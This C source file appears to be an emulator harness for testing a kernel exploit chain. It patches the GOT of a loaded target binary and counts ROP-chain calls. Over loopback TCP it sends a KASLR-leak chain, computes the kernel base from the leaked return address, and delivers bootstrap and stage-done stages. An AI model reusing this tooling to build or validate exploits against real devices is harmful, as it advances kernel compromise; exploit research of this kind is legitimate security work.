#include "emu.h"

// ── Offset parsing ────────────────────────────────────────────

int parse_offset(const char *arg) {
    char key[64];
    uint32_t val;
    if (sscanf(arg, "%63[^=]=0x%x", key, &val) != 2 &&
        sscanf(arg, "%63[^=]=%u", key, &val) != 2)
        return 0;
    #define TRY(f) if (strcmp(key, #f) == 0) { OFF.f = val; return 1; }
    TRY(buf_recv) TRY(data_start) TRY(timer_mgr) TRY(session_head)
    TRY(build_request) TRY(sendnotif) TRY(got_memset) TRY(got_close)
    TRY(dispatcher) TRY(pool_start) TRY(pool_end)
    TRY(plt_memcpy) TRY(plt_socketex) TRY(plt_bind) TRY(plt_listen) TRY(plt_accept)
    TRY(plt_ioctl) TRY(plt_read) TRY(plt_usleep)
    TRY(plt_pthread_create) TRY(plt_pthread_join) TRY(plt_pthread_mutex_unlock)
    TRY(signal_eventloop) TRY(thread_exit) TRY(sync_signal) TRY(sync_obj_direct)
    #undef TRY
    #define TRY_LK(f) if (strcmp(key, "lk_" #f) == 0) { LK_OFF.f = val; return 1; }
    TRY_LK(socket) TRY_LK(write) TRY_LK(read) TRY_LK(close)
    TRY_LK(pipe2) TRY_LK(getpid) TRY_LK(mmap) TRY_LK(recvfrom)
    TRY_LK(sendmsg) TRY_LK(setsockopt) TRY_LK(connect)
    TRY_LK(sysctlbyname) TRY_LK(kernel_dlsym) TRY_LK(clean_syscall)
    #undef TRY_LK
    if (strcmp(key, "rtmsg2_ret") == 0) { g_rtmsg2_ret_rva = val; return 1; }
    if (strcmp(key, "oid_a_kindByte3") == 0) { g_sysctl_sim.kindByte3_rva = val; return 1; }
    if (strcmp(key, "oid_a_deadSink") == 0) { g_sysctl_sim.deadSink_rva = val; return 1; }
    if (strcmp(key, "oid_a_arg1Value") == 0) { g_sysctl_sim.arg1Value_rva = val; return 1; }
    if (strcmp(key, "oid_a_handler") == 0) { g_sysctl_sim.handler_rva = val; return 1; }
    if (strcmp(key, "writable_kind") == 0) { g_sysctl_sim.writable_kind = val; return 1; }
    if (strcmp(key, "node_mutex") == 0) { g_sysctl_sim.node_mutex_rva = val; return 1; }
    if (strcmp(key, "kernel_base") == 0) {
        uint64_t v64 = 0;
        sscanf(arg + strlen("kernel_base="), "0x%lx", &v64);
        if (v64) { g_kernel_elf_base = v64; g_kernel_orig_base = v64; }
        return 1;
    }
    return 0;
}

// ── Stub functions ────────────────────────────────────────────

uint64_t stub_unknown() {
    void *ret = __builtin_return_address(0);
    uint64_t r = (uint64_t)ret;
    if (g_rop_phase) {
        g_rop_call_count++;
        if (r >= N_BASE && r < N_BASE + 0x400000)
            fprintf(stderr, "  [ROP] PLT call #%d from N+0x%lx\n", g_rop_call_count, r - N_BASE);
        else if (r >= LC_BASE && r < LC_BASE + 0x400000)
            fprintf(stderr, "  [ROP] ret to LC+0x%lx\n", r - LC_BASE);
        else if (r >= LK_BASE && r < LK_BASE + 0x400000)
            fprintf(stderr, "  [ROP] ret to LK+0x%lx\n", r - LK_BASE);
        else
            fprintf(stderr, "  [ROP] ret to 0x%lx\n", r);
        if (g_rop_call_count >= 8) {
            fprintf(stderr, "  [ROP] chain executing — %d PLT calls confirmed\n",
                    g_rop_call_count);
            g_crashed = 1;
            siglongjmp(g_crash_jmp, 99);
        }
    } else {
        if (r >= N_BASE && r < N_BASE + 0x200000)
            fprintf(stderr, "  [STUB_UNK] called from N+0x%lx\n", r - N_BASE);
    }
    return 0;
}

int stub_sendto(int fd, void *buf, size_t len, int flags,
                struct sockaddr *addr, socklen_t addrlen) {
    if (g_capture_count < MAX_CAPTURES && len < 2048) {
        memcpy(g_captures[g_capture_count].data, buf, len);
        g_captures[g_capture_count].len = len;
        g_capture_count++;
    }
    uint8_t *p = (uint8_t *)buf;
    if (len >= 4)
        fprintf(stderr, "    type=%d txid=%02x%02x%02x\n", p[0], p[1], p[2], p[3]);
    return (int)len;
}

int stub_get_time(uint64_t *out) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    *out = (uint64_t)ts.tv_sec * 1000000ULL + ts.tv_nsec / 1000;
    return 0;
}

uint64_t stub_get_time_ret() {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000ULL + ts.tv_nsec / 1000;
}

int stub_mutex_lock(void *m) { return 0; }
int stub_mutex_unlock(void *m) { return 0; }
int stub_condvar_wait(void *cv, void *m) { return 1; }
int stub_condvar_timedwait(void *cv, void *m, int t) { return 1; }
uint64_t stub_stack_canary() { return 0xDEADCAFE12345678ULL; }

int stub_klog_printf(const char *fmt, ...) {
    if (g_verbose) {
        va_list ap; va_start(ap, fmt);
        fprintf(stderr, "  [KLOG] "); vfprintf(stderr, fmt, ap);
        va_end(ap);
    }
    return 0;
}

// ── Real socket stubs (Phase 3+4 TCP pivot) ──────────────────

int64_t stub_real_socketex(int name, int domain, int type, int protocol, int unk) {
    int fd = socket(domain, type, protocol);
    if (g_verbose)
        fprintf(stderr, "  [SOCK] socketex(domain=%d, type=%d, proto=%d) → fd %d\n",
                domain, type, protocol, fd);
    if (g_rop_phase) g_rop_call_count++;
    return fd;
}

int64_t stub_real_bind(int fd, struct sockaddr *addr, socklen_t len) {
    struct sockaddr_in sa_linux = {};
    uint8_t *raw = (uint8_t *)addr;
    sa_linux.sin_family = raw[1];
    memcpy(&sa_linux.sin_port, raw + 2, 2);
    memcpy(&sa_linux.sin_addr, raw + 4, 4);
    int so_reuseaddr = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &so_reuseaddr, sizeof(so_reuseaddr));
    int r = bind(fd, (struct sockaddr *)&sa_linux, sizeof(sa_linux));
    if (g_rop_phase) g_rop_call_count++;
    return r;
}

int64_t stub_real_listen(int fd, int backlog) {
    int r = listen(fd, backlog);
    if (g_rop_phase) g_rop_call_count++;
    return r;
}

int64_t stub_real_accept(int fd, struct sockaddr *addr, socklen_t *len) {
    int cfd = accept(fd, addr, len);
    if (cfd >= 0) g_tcp_client_fd = cfd;
    if (g_rop_phase) g_rop_call_count++;
    return cfd;
}

int64_t stub_real_read(int fd, void *buf, size_t len) {
    ssize_t n = read(fd, buf, len);
    if (g_rop_phase) g_rop_call_count++;
    return n;
}

int64_t stub_real_ioctl(int fd, unsigned long req, void *arg) {
    if (req == 0x8004667E) req = FIONBIO;
    int r = ioctl(fd, req, arg);
    if (g_rop_phase) g_rop_call_count++;
    return r;
}

int64_t stub_real_usleep(uint64_t us) {
    if (us > 1000000) us = 100000;
    usleep((useconds_t)us);
    if (g_rop_phase) g_rop_call_count++;
    return 0;
}

// ── TCP helper thread ─────────────────────────────────────────

void _tcp_send_all(int fd, const uint8_t *buf, size_t len) {
    size_t sent = 0;
    while (sent < len) {
        ssize_t n = write(fd, buf + sent, len - sent);
        if (n <= 0) break;
        sent += n;
    }
}

void *tcp_helper_thread(void *arg) {
    auto *ha = (TcpHelperArgs *)arg;
    usleep(200000);

    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) { perror("  [TCP-helper] socket"); return nullptr; }

    struct sockaddr_in sa = {};
    sa.sin_family = AF_INET;
    sa.sin_port = htons(ha->port);
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);

    int retries = 20;
    while (retries-- > 0) {
        if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0) break;
        usleep(100000);
    }
    if (retries < 0) {
        fprintf(stderr, "  [TCP-helper] connect failed\n");
        close(fd); return nullptr;
    }

    if (g_verbose)
        fprintf(stderr, "  [TCP-helper] connected\n");

    if (ha->kaslr_len) {
        if (g_verbose)
            fprintf(stderr, "  [TCP-helper] sending KASLR chain (%zu bytes)\n", ha->kaslr_len);
        _tcp_send_all(fd, ha->kaslr, ha->kaslr_len);

        uint8_t leak_buf[2048];
        ssize_t leak_len = read(fd, leak_buf, sizeof(leak_buf));
        if (leak_len > 0) {
            if (g_verbose)
                fprintf(stderr, "  [TCP-helper] received %zd bytes of RTM leak\n", leak_len);
            if (leak_len >= 0x1AF && ha->rtmsg2_ret_rva) {
                uint16_t msglen;
                memcpy(&msglen, leak_buf, 2);
                if (msglen > 0x98 + 0x58) {
                    uint64_t author_start = msglen - 0x98 - 0x58;
                    uint64_t leak_off = author_start + 0xa8;
                    if (leak_off + 8 <= (uint64_t)leak_len) {
                        uint64_t rtmsg2_ret;
                        memcpy(&rtmsg2_ret, leak_buf + leak_off, 8);
                        uint64_t kbase = rtmsg2_ret - ha->rtmsg2_ret_rva;
                        int valid = (kbase >= 0xFFFFFFFF80000000ULL &&
                                     kbase <= 0xFFFFFFFFFFFFC000ULL &&
                                     (kbase & 0x3FFF) == 0);
                        fprintf(stderr, "  [TCP-helper] KASLR: rtmsg2_ret=0x%lx → kbase=0x%lx%s\n",
                                rtmsg2_ret, kbase, valid ? " ✓" : " BAD");
                    }
                }
            }
        }

        if (ha->bootstrap_len && leak_len > 0) {
            if (g_verbose)
                fprintf(stderr, "  [TCP-helper] sending bootstrap (%zu bytes)\n",
                        ha->bootstrap_len);
            _tcp_send_all(fd, ha->bootstrap, ha->bootstrap_len);

            uint8_t echo[8] = {0};
            ssize_t echo_len = read(fd, echo, 8);
            if (g_verbose) {
                uint32_t e1 = 0, e2 = 0;
                if (echo_len >= 8) { memcpy(&e1, echo, 4); memcpy(&e2, echo+4, 4); }
                fprintf(stderr, "  [TCP-helper] echo: %08x %08x (%zd bytes)%s\n",
                        e1, e2, echo_len,
                        (e1 == 0xDEADBEEF && e2 == 0xCAFEF00D) ? " ✓" : " BAD");
            }

            if (ha->stage_done_len && echo_len > 0) {
                if (g_verbose)
                    fprintf(stderr, "  [TCP-helper] sending stage_done (%zu bytes)\n",
                            ha->stage_done_len);
                _tcp_send_all(fd, ha->stage_done, ha->stage_done_len);

                uint8_t ack[4] = {0};
                ssize_t ack_len = read(fd, ack, 4);
                if (g_verbose) {
                    uint32_t v = 0; if (ack_len >= 4) memcpy(&v, ack, 4);
                    fprintf(stderr, "  [TCP-helper] ack: 0x%08x (%zd bytes)%s\n",
                            v, ack_len, v == 0x444F4E45 ? " ✓ DONE" : "");
                }
            }
        }
    }

    usleep(50000);
    close(fd);
    return nullptr;
}

// ── PLT scanner ───────────────────────────────────────────────

void scan_plt() {
    uint64_t scan_start = g_code_end > 0x1000 ? g_code_end - 0x1000 : 0;
    uint64_t scan_end = g_code_end;

    for (uint64_t addr = scan_start; addr + 6 <= scan_end; addr++) {
        if (g_base[addr] == 0xFF && g_base[addr+1] == 0x25) {
            int32_t disp;
            memcpy(&disp, g_base + addr + 2, 4);
            uint64_t got = addr + 6 + disp;
            if (got >= g_relro_start && got < g_bss_end &&
                g_plt_count < MAX_PLT) {
                g_plt_map[g_plt_count].plt = (uint32_t)addr;
                g_plt_map[g_plt_count].got = (uint32_t)got;
                g_plt_count++;
            }
        }
    }
    printf("  PLT scan: %d stubs found in 0x%lx-0x%lx\n",
           g_plt_count, scan_start, scan_end);
}

uint32_t got_for_plt(uint32_t plt_addr) {
    for (int i = 0; i < g_plt_count; i++)
        if (g_plt_map[i].plt == plt_addr)
            return g_plt_map[i].got;
    return 0;
}

// ── GOT auto-patcher ──────────────────────────────────────────

void patch_got_auto() {
    struct { uint32_t plt_off; const char *name; void *stub; } plt_stubs[] = {
        {OFF.plt_memcpy,              "memcpy",          (void *)memcpy},
        {OFF.plt_socketex,            "socketex",        (void *)stub_unknown},
        {OFF.plt_bind,                "bind",            (void *)stub_unknown},
        {OFF.plt_listen,              "listen",          (void *)stub_unknown},
        {OFF.plt_accept,              "accept",          (void *)stub_unknown},
        {OFF.plt_ioctl,               "ioctl",           (void *)stub_unknown},
        {OFF.plt_read,                "read",            (void *)stub_unknown},
        {OFF.plt_usleep,              "usleep",          (void *)stub_unknown},
        {OFF.plt_pthread_create,      "pthread_create",  (void *)stub_unknown},
        {OFF.plt_pthread_join,        "pthread_join",    (void *)stub_unknown},
        {OFF.plt_pthread_mutex_unlock,"mutex_unlock",    (void *)stub_mutex_unlock},
        {0, nullptr, nullptr}
    };

    int named = 0;
    for (int i = 0; plt_stubs[i].name; i++) {
        if (plt_stubs[i].plt_off == 0) continue;
        uint32_t got = got_for_plt(plt_stubs[i].plt_off);
        if (got) {
            *(uint64_t *)(g_base + got) = (uint64_t)plt_stubs[i].stub;
            named++;
            if (g_verbose)
                printf("    PLT 0x%05x → GOT 0x%05x = %s\n",
                       plt_stubs[i].plt_off, got, plt_stubs[i].name);
        }
    }

    if (OFF.got_memset) {
        *(uint64_t *)(g_base + OFF.got_memset) = (uint64_t)memset;
        named++;
    }
    if (OFF.got_close) {
        *(uint64_t *)(g_base + OFF.got_close) = (uint64_t)stub_unknown;
        named++;
    }

    for (int i = 0; i < g_plt_count; i++) {
        uint32_t got = g_plt_map[i].got;
        uint64_t val = *(uint64_t *)(g_base + got);
        if (val == (uint64_t)memcpy || val == (uint64_t)memset ||
            val == (uint64_t)stub_sendto || val == (uint64_t)stub_unknown ||
            val == (uint64_t)stub_mutex_lock || val == (uint64_t)stub_mutex_unlock ||
            val == (uint64_t)stub_condvar_wait || val == (uint64_t)stub_condvar_timedwait ||
            val == (uint64_t)stub_get_time_ret || val == (uint64_t)stub_klog_printf ||
            val == (uint64_t)stub_stack_canary || val == (uint64_t)stub_get_time ||
            val == (uint64_t)snprintf || val == (uint64_t)strcmp || val == (uint64_t)abort)
            continue;
    }

    int swept = 0;
    for (int i = 0; i < g_plt_count; i++) {
        uint32_t got = g_plt_map[i].got;
        uint64_t val = *(uint64_t *)(g_base + got);
        if (val == (uint64_t)memcpy || val == (uint64_t)memset ||
            val == (uint64_t)stub_sendto || val == (uint64_t)stub_unknown ||
            val == (uint64_t)stub_mutex_lock || val == (uint64_t)stub_mutex_unlock ||
            val == (uint64_t)stub_condvar_wait || val == (uint64_t)stub_condvar_timedwait ||
            val == (uint64_t)stub_get_time_ret || val == (uint64_t)stub_klog_printf ||
            val == (uint64_t)stub_stack_canary || val == (uint64_t)stub_get_time ||
            val == (uint64_t)snprintf || val == (uint64_t)strcmp || val == (uint64_t)abort)
            continue;
        *(uint64_t *)(g_base + got) = (uint64_t)stub_unknown;
        swept++;
    }

    {
        uint32_t scan_lo = OFF.build_request > 0x8000 ? OFF.build_request - 0x8000 : 0;
        uint32_t scan_hi = OFF.build_request + 0x4000;
        if (scan_hi > g_code_end) scan_hi = (uint32_t)g_code_end;
        int auto_patched = 0;
        for (uint32_t addr = scan_lo; addr + 5 < scan_hi; addr++) {
            if (g_base[addr] != 0xE8) continue;
            int32_t disp;
            memcpy(&disp, g_base + addr + 1, 4);
            uint32_t target = addr + 5 + disp;
            uint32_t got = got_for_plt(target);
            if (!got) continue;
            uint64_t cur = *(uint64_t *)(g_base + got);
            if (cur != (uint64_t)stub_unknown) continue;
            int matched = 0;
            (void)matched;
        }
        for (uint32_t addr = 0x4000; addr + 5 < (uint32_t)g_code_end; addr++) {
            if (g_base[addr] != 0xE8) continue;
            int32_t disp;
            memcpy(&disp, g_base + addr + 1, 4);
            uint32_t target = addr + 5 + disp;
            uint32_t got = got_for_plt(target);
            if (!got) continue;
            uint64_t cur = *(uint64_t *)(g_base + got);
            if (cur != (uint64_t)stub_unknown) continue;
            int is_sendto = 0;
            for (uint32_t check = addr > 0x30 ? addr - 0x30 : 0; check < addr; check++) {
                if (g_base[check] == 0x81 &&
                    g_base[check+2] == 0x00 && g_base[check+3] == 0x00 &&
                    g_base[check+4] == 0x02 && g_base[check+5] == 0x40) {
                    is_sendto = 1; break;
                }
            }
            if (is_sendto) {
                *(uint64_t *)(g_base + got) = (uint64_t)stub_sendto;
                if (g_verbose) printf("    sendto auto-detected: GOT 0x%x (PLT 0x%x)\n", got, target);
                auto_patched++;
            }
        }
        for (uint32_t addr = 0x8000; addr + 5 < (uint32_t)g_code_end; addr++) {
            if (g_base[addr] != 0xE8) continue;
            int32_t disp;
            memcpy(&disp, g_base + addr + 1, 4);
            uint32_t target = addr + 5 + disp;
            uint32_t got = got_for_plt(target);
            if (!got) continue;
            uint64_t cur = *(uint64_t *)(g_base + got);
            if (cur != (uint64_t)stub_unknown) continue;
            uint32_t after = addr + 5;
            if (g_base[after] == 0x48 && g_base[after+1] == 0x89 &&
                g_base[after+2] == 0x03) {
                *(uint64_t *)(g_base + got) = (uint64_t)stub_get_time_ret;
                if (g_verbose) printf("    get_time auto-detected: GOT 0x%x\n", got);
                auto_patched++;
            }
        }
        if (g_verbose) printf("    auto-patched %d GOT entries from code scan\n", auto_patched);
    }

    for (uint64_t off = g_relro_start; off + 8 <= g_relro_end; off += 8) {
        uint64_t *slot = (uint64_t *)(g_base + off);
        uint64_t val = *slot;
        if (val >= (uint64_t)g_base && val < (uint64_t)g_base + g_mapped_size) continue;
        if (val == (uint64_t)stub_unknown) continue;
        if (val == 0) continue;
        if (val > 0 && val < g_bss_end) {
            *slot = N_BASE + val;
        }
    }

    for (uint64_t off = g_relro_start; off + 8 <= g_relro_end; off += 8) {
        uint64_t val = *(uint64_t *)(g_base + off);
        if (val == 0)
            *(uint64_t *)(g_base + off) = (uint64_t)stub_unknown;
    }

    {
        uint32_t min_plt_got = 0xFFFFFFFF;
        for (int i = 0; i < g_plt_count; i++)
            if (g_plt_map[i].got < min_plt_got) min_plt_got = g_plt_map[i].got;
        if (min_plt_got > g_relro_start) {
            for (uint32_t off = g_relro_start; off < min_plt_got; off += 8) {
                *(uint64_t *)(g_base + off) = (uint64_t)&g_stack_canary;
            }
        }
    }

    if (OFF.plt_pthread_mutex_unlock) {
        uint32_t unlock_got = got_for_plt(OFF.plt_pthread_mutex_unlock);
        if (unlock_got) {
            for (int i = 0; i < g_plt_count; i++) {
                if (g_plt_map[i].got == unlock_got) {
                    for (int j = i - 5; j <= i + 5 && j < g_plt_count; j++) {
                        if (j < 0) continue;
                        uint32_t g = g_plt_map[j].got;
                        if (g == unlock_got) {
                            *(uint64_t *)(g_base + g) = (uint64_t)stub_mutex_unlock;
                        } else if (g < unlock_got && g > unlock_got - 0x20) {
                            uint64_t val = *(uint64_t *)(g_base + g);
                            if (val == (uint64_t)stub_unknown) {
                                if (unlock_got - g == 0x18)
                                    *(uint64_t *)(g_base + g) = (uint64_t)stub_mutex_lock;
                                else if (unlock_got - g == 0x10)
                                    *(uint64_t *)(g_base + g) = (uint64_t)stub_condvar_wait;
                                else if (unlock_got - g == 0x08)
                                    *(uint64_t *)(g_base + g) = (uint64_t)stub_condvar_timedwait;
                            }
                        }
                    }
                    break;
                }
            }
        }
    }

    if (OFF.plt_memcpy) {
        for (int i = 0; i < g_plt_count; i++) {
            if (g_plt_map[i].plt == OFF.plt_memcpy) {
                for (int j = i - 4; j < i; j++) {
                    if (j < 0) continue;
                    uint32_t g = g_plt_map[j].got;
                    uint64_t val = *(uint64_t *)(g_base + g);
                    if (val == (uint64_t)stub_unknown) {
                        if (j == i - 2) *(uint64_t *)(g_base + g) = (uint64_t)snprintf;
                        else if (j == i - 1) *(uint64_t *)(g_base + g) = (uint64_t)strcmp;
                    }
                }
                break;
            }
        }
    }

    if (OFF.got_memset) {
        for (int i = 0; i < g_plt_count; i++) {
            uint32_t g = g_plt_map[i].got;
            if (g >= OFF.got_memset - 0x70 && g <= OFF.got_memset - 0x50) {
                *(uint64_t *)(g_base + g) = (uint64_t)stub_sendto;
                if (g_verbose)
                    printf("    sendto heuristic: GOT 0x%05x\n", g);
                break;
            }
        }
    }

    if (OFF.got_memset) {
        for (int i = 0; i < g_plt_count; i++) {
            uint32_t g = g_plt_map[i].got;
            if (g >= OFF.got_memset + 0x40 && g <= OFF.got_memset + 0x50) {
                *(uint64_t *)(g_base + g) = (uint64_t)stub_get_time_ret;
                if (g_verbose)
                    printf("    get_time heuristic: GOT 0x%05x\n", g);
                break;
            }
        }
    }

    if (OFF.pool_start)
        *(uint32_t *)(g_base + OFF.pool_start - 8) = 1;
    {
        uint32_t sock_off = OFF.session_head + 0x30;
        *(uint32_t *)(g_base + sock_off) = 42;
        if (g_verbose) printf("    socket fd at 0x%x = 42\n", sock_off);
    }

    if (OFF.plt_pthread_create) {
        for (int i = 0; i < g_plt_count; i++) {
            if (g_plt_map[i].plt == OFF.plt_pthread_create) {
                if (i + 1 < g_plt_count)
                    *(uint64_t *)(g_base + g_plt_map[i+1].got) = (uint64_t)stub_klog_printf;
                break;
            }
        }
    }

    /* Catch-all: any PLT GOT entry still pointing outside our mapped ranges
       gets stub_unknown. This handles PLT stubs the heuristic didn't name. */
    int catchall = 0;
    for (int i = 0; i < g_plt_count; i++) {
        uint32_t g = g_plt_map[i].got;
        uint64_t val = *(uint64_t *)(g_base + g);
        if (val >= N_BASE && val < N_BASE + g_mapped_size) continue;
        if (val >= LC_BASE && val < LC_BASE + 0x200000) continue;
        if (val >= LK_BASE && val < LK_BASE + 0x100000) continue;
        if (val >= KERNEL_BASE) continue;
        if (val >= 0x100000000ULL) continue;
        *(uint64_t *)(g_base + g) = (uint64_t)stub_unknown;
        catchall++;
    }

    printf("  GOT patched: %d named, %d swept, %d catchall → stub_unknown\n",
           named, swept, catchall);
}

void patch_got_live_tcp() {
    struct { uint32_t plt_off; void *stub; } swaps[] = {
        {OFF.plt_socketex,  (void *)stub_real_socketex},
        {OFF.plt_bind,      (void *)stub_real_bind},
        {OFF.plt_listen,    (void *)stub_real_listen},
        {OFF.plt_accept,    (void *)stub_real_accept},
        {OFF.plt_read,      (void *)stub_real_read},
        {OFF.plt_ioctl,     (void *)stub_real_ioctl},
        {OFF.plt_usleep,    (void *)stub_real_usleep},
        {0, nullptr}
    };
    for (int i = 0; swaps[i].stub; i++) {
        if (!swaps[i].plt_off) continue;
        uint32_t got = got_for_plt(swaps[i].plt_off);
        if (got)
            *(uint64_t *)(g_base + got) = (uint64_t)swaps[i].stub;
    }
    g_live_tcp = 1;
}

void patch_got_restore_stubs() {
    uint32_t restore[] = {
        OFF.plt_socketex, OFF.plt_bind, OFF.plt_listen,
        OFF.plt_accept, OFF.plt_read, OFF.plt_ioctl,
        OFF.plt_usleep, 0
    };
    for (int i = 0; restore[i]; i++) {
        uint32_t got = got_for_plt(restore[i]);
        if (got)
            *(uint64_t *)(g_base + got) = (uint64_t)stub_unknown;
    }
    g_live_tcp = 0;
}
